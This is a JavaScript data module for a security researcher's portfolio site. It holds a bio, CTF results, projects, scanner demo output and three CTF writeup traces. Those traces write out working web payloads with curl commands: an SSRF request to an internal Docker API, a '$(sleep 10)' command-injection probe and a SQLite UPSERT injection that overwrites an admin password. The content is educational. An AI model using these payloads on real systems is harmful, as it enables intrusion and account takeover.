/**
 * Authentic data definitions, educational pipeline demos, and wire-trace formatters
 * for achux.xyz. Every portfolio fact, placement, payout, project, writeup, and link
 * comes directly from Achraf Ouazzani Chahidi's site.
 */

export const LAYERS = [
  { id: 'top', layer: 'LAYER:00', slug: 'hero', req: 'GET / HTTP/1.1', status: '200 OK' },
  { id: 'whoami', layer: 'LAYER:01', slug: 'whoami', req: 'GET /whoami HTTP/1.1', status: '200 OK · F1ux' },
  { id: 'record', layer: 'LAYER:02', slug: 'record', req: 'GET /record HTTP/1.1', status: '200 OK' },
  { id: 'bugs', layer: 'LAYER:03', slug: 'bugs', req: 'GET /bugs HTTP/1.1', status: '200 OK · ACH21' },
  { id: 'work', layer: 'LAYER:04', slug: 'work', req: 'GET /work HTTP/1.1', status: '200 OK · 5 projects' },
  { id: 'writeups', layer: 'LAYER:05', slug: 'writeups', req: 'GET /writeups HTTP/1.1', status: '200 OK · 3 requests' },
  { id: 'contact', layer: 'LAYER:06', slug: 'contact', req: 'GET /contact HTTP/1.1', status: '200 OK · 21@achux.xyz' },
];

export const ROLES = ['Web security', 'CTF player', 'Bug hunter', 'Writeups'];

/**
 * Interactive 4-agent coaching team overview for NoeSIS (ACHUX21/NoeSIS).
 */
export const NOESIS_AGENTS = {
  main: {
    id: 'main',
    role: 'ROUTER · ORCHESTRATOR',
    title: 'Main Agent',
    summary:
      'Routes every learner turn across Mentor, Examiner, and Archivist while enforcing the "guide, not solve" boundary and keeping flags strictly local.',
    highlights: 'Pluggable LLM routing (Ollama, OpenAI, OpenRouter, OpenAI-Compatible) · per-agent model overrides · session-scoped tool policy.',
  },
  mentor: {
    id: 'mentor',
    role: 'TEACHES · SOCRATIC',
    title: 'Mentor Agent',
    summary:
      'Coaches web security methodology without handing out exploits or flags. Guides learners through 6 instant loopback drills and bounded /hint nudges.',
    highlights: '6 zero-Docker loopback labs (methods, cookies, access control, SQLi, XSS, SSRF) · built-in HTTP Repeater & spoiler-gated Source Explorer.',
  },
  examiner: {
    id: 'examiner',
    role: 'EVALUATES · HONEST EVIDENCE',
    title: 'Examiner Agent',
    summary:
      'Produces evidence-linked formative rubric proposals tied to real attempts and notebook exchanges—never treating unknown skills as zero.',
    highlights: 'Zoomable 4-tier Skill Graph (DAG) & Scaled Radar (0–3) · private 0600 SQLite evidence ledger with SHA-256 artifacts.',
  },
  archivist: {
    id: 'archivist',
    role: 'DISCOVERY · LAB OPS',
    title: 'Archivist Agent',
    summary:
      'Discovers spoiler-free web challenges from sajjadium/ctf-archives, indexes white-box vs. black-box signals, and surfaces papers via OpenAlex & local Firecrawl.',
    highlights: 'Explicit consent before local Docker builds · verified post-challenge teardown (Docker + TCP probes confirm ports are down).',
  },
};

/**
 * Defensive pre-install inspection samples illustrating packguard's
 * 3-stage local pipeline (Static Analysis -> Typosquat Check -> Local Ollama).
 */
export const PACKGUARD_SAMPLES = {
  express: {
    pkg: 'express@4.21.2 (npm)',
    verdict: 'clean',
    stages: [
      { state: 'clean', tag: 'PASS', line: '[01/static]    No postinstall scripts or obfuscated eval calls detected.' },
      { state: 'clean', tag: 'PASS', line: '[02/typosquat] Exact canonical registry match (0.00 edit distance).' },
      { state: 'clean', tag: 'PASS', line: '[03/ollama]    Local model verdict: SAFE (confidence 0.99 · offline).' },
    ],
    summary: 'RESULT: ALLOW INSTALL — scanned locally in 184ms. Nothing left the machine.',
  },
  typosquat: {
    pkg: 'expres-js@1.0.3 (npm)',
    verdict: 'flagged',
    stages: [
      { state: 'clean', tag: 'PASS', line: '[01/static]    Metadata parsed; minimal wrapper package structure.' },
      { state: 'flagged', tag: 'WARN', line: '[02/typosquat] High similarity to popular package "express" (Levenshtein: 1).' },
      { state: 'flagged', tag: 'BLOCK', line: '[03/ollama]    Local model verdict: LIKELY TYPOSQUAT — install paused.' },
    ],
    summary: 'RESULT: BLOCKED PRE-INSTALL — review publisher identity before proceeding.',
  },
  hook: {
    pkg: 'py-utils-helper@0.1.9 (PyPI)',
    verdict: 'flagged',
    stages: [
      { state: 'flagged', tag: 'FLAG', line: '[01/static]    setup.py invokes subprocess + base64 decode during install.' },
      { state: 'clean', tag: 'PASS', line: '[02/typosquat] No close collision with top-5000 PyPI names.' },
      { state: 'flagged', tag: 'BLOCK', line: '[03/ollama]    Local model verdict: SUSPICIOUS INSTALL HOOK — quarantined.' },
    ],
    summary: 'RESULT: BLOCKED PRE-INSTALL — flagged by static analyzer & local Ollama triage.',
  },
};

export const WRITEUP_TRACES = {
  pearlctf: {
    id: 'pearlctf',
    event: 'PearlCTF 2025',
    title: 'SSRF to Docker socket → container escape',
    url: 'https://blog.achux.xyz/posts/pearlctf/',
    lines: [
      { off: '0000', text: 'POST / HTTP/1.1', type: 'req' },
      { off: '0010', text: 'Host: tic-tac-toe-2be65176aac79f13.ctf.pearlctf.in', type: 'hdr' },
      { off: '0043', text: 'Content-Type: application/json', type: 'hdr' },
      { off: '0062', text: '', type: 'blank' },
      {
        off: '0063',
        text: '{ "state": "_________", "api": {"http://": "http://127.0.0.1:2375/info#"}, "action": "get" }',
        type: 'body',
      },
    ],
    vector: '"http://127.0.0.1:2375/info#"',
    raw:
      'POST / HTTP/1.1\r\n' +
      'Host: tic-tac-toe-2be65176aac79f13.ctf.pearlctf.in\r\n' +
      'Content-Type: application/json\r\n\r\n' +
      '{ "state": "_________", "api": {"http://": "http://127.0.0.1:2375/info#"}, "action": "get" }',
    curl:
      "curl -s -X POST 'http://tic-tac-toe-2be65176aac79f13.ctf.pearlctf.in/' \\\n" +
      "  -H 'Content-Type: application/json' \\\n" +
      '  -d \'{ "state": "_________", "api": {"http://": "http://127.0.0.1:2375/info#"}, "action": "get" }\'',
    replay: {
      status: 'HTTP/1.1 200 OK',
      latency: '18 ms · internal Docker API response (illustrated)',
      body:
        '{\n' +
        '  "ID": "docker-daemon-local",\n' +
        '  "ContainersRunning": 1,\n' +
        '  "ServerVersion": "24.0.x",\n' +
        '  "Note": "Daemon metadata & container ID exposed via unauthenticated 127.0.0.1:2375"\n' +
        '}',
      timingPct: 14,
    },
    steps: [
      {
        num: 'STEP 01',
        title: 'Redirect API target',
        detail: 'The JSON body overrides the backend request prefix using a trailing "#" fragment so the server fetches http://127.0.0.1:2375/info.',
      },
      {
        num: 'STEP 02',
        title: 'Enumerate Docker daemon',
        detail: 'The unauthenticated local Docker daemon responds with host metadata and active container identifiers.',
      },
      {
        num: 'STEP 03',
        title: 'Pivot to full writeup',
        detail: 'Using the exposed Docker API and container ID documented in the blog writeup, the solve escapes the container to recover the CTF flag.',
      },
    ],
  },
  uoftctf: {
    id: 'uoftctf',
    event: 'UofTCTF 2024',
    title: 'FFmpeg command injection & web cache deception',
    url: 'https://blog.achux.xyz/posts/uoftctf/',
    lines: [{ off: '0000', text: '$(sleep 10)', type: 'body' }],
    vector: '$(sleep 10)',
    raw: '$(sleep 10)',
    curl:
      "# Timing probe placed into Voice Changer's FFmpeg argument\n" +
      "PROBE='$(sleep 10)'\n" +
      '# Observed response delay: ~10 seconds (blind timing confirmation)',
    replay: {
      status: 'HTTP/1.1 200 OK (delayed)',
      latency: '10,042 ms · blind timing oracle confirmed (illustrated)',
      body:
        'Request dispatched -> Voice Changer FFmpeg invocation\n' +
        'Elapsed response time: 10.04s (baseline: 0.14s)\n' +
        'Timing delta confirms unsanitized parameter evaluation.',
      timingPct: 100,
    },
    steps: [
      {
        num: 'STEP 01',
        title: 'Probe timing oracle',
        detail: 'Placing $(sleep 10) inside the Voice Changer FFmpeg input introduces a deterministic 10-second response delay.',
      },
      {
        num: 'STEP 02',
        title: 'Confirm argument handling',
        detail: 'Comparing the ~10s response time against baseline confirms how user input reaches the media processing command.',
      },
      {
        num: 'STEP 03',
        title: 'Chain & document',
        detail: 'Full UofTCTF 2024 post on blog.achux.xyz covers both Voice Changer and the web cache deception challenge.',
      },
    ],
  },
  uscctf: {
    id: 'uscctf',
    event: 'USC-CTF 2024',
    title: 'SQLite3 injection via UPSERT',
    url: 'https://blog.achux.xyz/posts/usc-spookyql/',
    lines: [
      { off: '0000', text: 'POST /register HTTP/1.1', type: 'req' },
      { off: '0018', text: 'Host: usc-spookyql.chals.io', type: 'hdr' },
      { off: '0034', text: 'Content-Type: application/x-www-form-urlencoded', type: 'hdr' },
      { off: '0064', text: '', type: 'blank' },
      {
        off: '0065',
        text: "username=admin', 'meow') ON CONFLICT(username) DO UPDATE SET password = 'achuxer';--&password=password",
        type: 'body',
      },
    ],
    vector: "admin', 'meow') ON CONFLICT(username) DO UPDATE SET password = 'achuxer';--",
    raw:
      'POST /register HTTP/1.1\r\n' +
      'Host: usc-spookyql.chals.io\r\n' +
      'Content-Type: application/x-www-form-urlencoded\r\n\r\n' +
      "username=admin', 'meow') ON CONFLICT(username) DO UPDATE SET password = 'achuxer';--&password=password",
    curl:
      "curl -s -X POST 'https://usc-spookyql.chals.io/register' \\\n" +
      "  -H 'Content-Type: application/x-www-form-urlencoded' \\\n" +
      '  --data-raw "username=admin\', \'meow\') ON CONFLICT(username) DO UPDATE SET password = \'achuxer\';--&password=password"',
    replay: {
      status: 'HTTP/1.1 302 Found',
      latency: '24 ms · /register -> /login -> /dashboard (illustrated)',
      body:
        'Location: /login\n' +
        'SQLite ON CONFLICT(username) branch updates the existing admin row.\n' +
        'Authenticating with the hashed password opens /dashboard with the challenge flag.',
      timingPct: 22,
    },
    steps: [
      {
        num: 'STEP 01',
        title: 'Break INSERT tuple',
        detail: 'The /register username field closes the SQLite INSERT values clause and appends an ON CONFLICT(username) DO UPDATE clause.',
      },
      {
        num: 'STEP 02',
        title: 'Store hashed credential',
        detail: 'Because the existing admin row triggers the conflict clause, the posted solve writes a known hashed password to admin.',
      },
      {
        num: 'STEP 03',
        title: 'Read /dashboard flag',
        detail: 'Logging in as admin with the updated password grants access to /dashboard to read the CTF flag.',
      },
    ],
  },
};

export const CLI_DATA = {
  whoami: [
    'Achraf Ouazzani Chahidi  <21@achux.xyz>',
    'Web bugs, CTF challenges, writeups. Dalian, from Casablanca.',
    '',
    '  Dalian    BSc Computer Science, Dalian Polytechnic University (2025-2029)',
    '            IT Support Specialist, DPU (Apr 2026-)',
    '  Swift IT  Junior Penetration Tester, Casablanca (Jan-Mar 2025)',
    '  eJPTv2    INE · ID 89951440 · valid to Dec 2026',
    '  F1ux      Member, listed as ACHUX21',
    '',
    '  "meow~ lost in the wired"',
  ],
  record: [
    'CTF PLACEMENTS (80,000 DH combined team prizes)',
    '  1st   MCSC v12 (INSEC ENSIAS)               PLOTONEA   Apr 2025   15,000 DH',
    '  1st   IDEH v6 CTF (Akasec / CIT INPT)       PLOTONEA   Apr 2025    9,000 DH',
    '  1st   AISEC CTF (ENSA / GCDSTE)             PLOTONEA   May 2025   16,000 DH',
    '  2nd   Cyber Odyssey 2024 open (Akasec)      L3AK MA    Dec 2024   40,000 DH',
    '  14th  HTB Cyber Apocalypse 2024             L3ak       2024       --',
    '',
    'BUG BOUNTIES ($2,300 USD total)',
    '  Viator                        High   Bugcrowd ACH21   10 Aug 2026   $2,150 USD',
    '  Undisclosed Moroccan company  P4     Unpublished      --              $150 USD',
  ],
  bugs: [
    'COORDINATED VULNERABILITY DISCLOSURES',
    '  [High] Viator — Bugcrowd ACH21 — accepted 10 Aug 2026 — $2,150 USD',
    '         Fixed. Bugcrowd has not published the vulnerability class.',
    '  [P4]   Undisclosed Moroccan company — Unpublished — $150 USD',
    '         The company name is not shared.',
    '  Total disclosed bounties: $2,300 USD',
  ],
  work: [
    'PROJECTS (5)',
    '  * NoeSIS                 Local-first CTF & security coaching companion (PydanticAI, FastAPI, React 19)',
    '                           https://github.com/ACHUX21/NoeSIS',
    '  * packguard              npm/PyPI pre-install scanner (static, typosquat, local Ollama)',
    '                           https://github.com/ACHUX21/packguard',
    '  * checker-CVE-2024-6387  Threaded OpenSSH regreSSHion scanner (Python)',
    '                           https://github.com/ACHUX21/checker-CVE-2024-6387',
    '  * CTF-Archive [PRIVATE]  Flask/SQLAlchemy/JWT/Socket.IO/Redis archive app',
    '  * blog.achux.xyz         28 writeups (Astro, Svelte, Tailwind)',
    '                           https://blog.achux.xyz',
  ],
  noesis: [
    'NoeSIS — "Guide, not solve." (MIT · Local-first)',
    '  Repo       https://github.com/ACHUX21/NoeSIS',
    '  Agents     Main -> Mentor (teaches) | Examiner (evaluates) | Archivist (discovery)',
    '  Labs       6 instant loopback drills + local Docker CTF harness w/ verified teardown',
    '  Workbench  HTTP Repeater, spoiler-gated Source Explorer, Skill Graph (DAG) & Radar',
    '  Stack      Python 3.11+, FastAPI, PydanticAI, React 19, TypeScript, SQLite (0600), Docker',
    '  Run        uv sync && uv run noesis',
  ],
  writeups: [
    'FEATURED REQUEST TRACES (3 of 28 on blog.achux.xyz)',
    '  1. PearlCTF 2025 — SSRF to Docker socket -> container escape',
    '     https://blog.achux.xyz/posts/pearlctf/',
    '  2. UofTCTF 2024  — FFmpeg command injection & web cache deception',
    '     https://blog.achux.xyz/posts/uoftctf/',
    '  3. USC-CTF 2024  — SQLite3 injection via UPSERT',
    '     https://blog.achux.xyz/posts/usc-spookyql/',
  ],
  contact: [
    'Email      21@achux.xyz',
    'GitHub     https://github.com/ACHUX21',
    'Bugcrowd   https://bugcrowd.com/h/ACH21',
    'LinkedIn   https://linkedin.com/in/achux21',
    'F1ux       https://blog.f1ux.team/members/',
    'CTFtime    https://ctftime.org/user/150843  (team: 417727)',
    'Blog       https://blog.achux.xyz',
    'TryHackMe  https://tryhackme.com/p/achux21',
  ],
  cert: [
    'INE eJPTv2 — Junior Penetration Tester',
    '  Credential ID : 89951440',
    '  Valid Through : Dec 2026',
    '  Verify URL    : https://certs.ine.com/b1e71810-8c7d-45d1-a860-0766446b8171',
  ],
};

/**
 * Generates an authentic canonical 16-byte-per-row hex + ASCII dump
 * from any UTF-8 string.
 */
export function toHexDump(str) {
  const bytes = new TextEncoder().encode(str);
  const rows = [];
  for (let i = 0; i < bytes.length; i += 16) {
    const slice = bytes.slice(i, i + 16);
    const off = i.toString(16).padStart(4, '0');
    const hexParts = [];
    let ascii = '';
    for (let j = 0; j < 16; j++) {
      if (j < slice.length) {
        const b = slice[j];
        hexParts.push(b.toString(16).padStart(2, '0'));
        ascii += b >= 32 && b <= 126 ? String.fromCharCode(b) : '.';
      } else {
        hexParts.push('  ');
        ascii += ' ';
      }
      if (j === 7) hexParts.push('');
    }
    rows.push({ off, hex: hexParts.join(' '), ascii });
  }
  return rows;
}
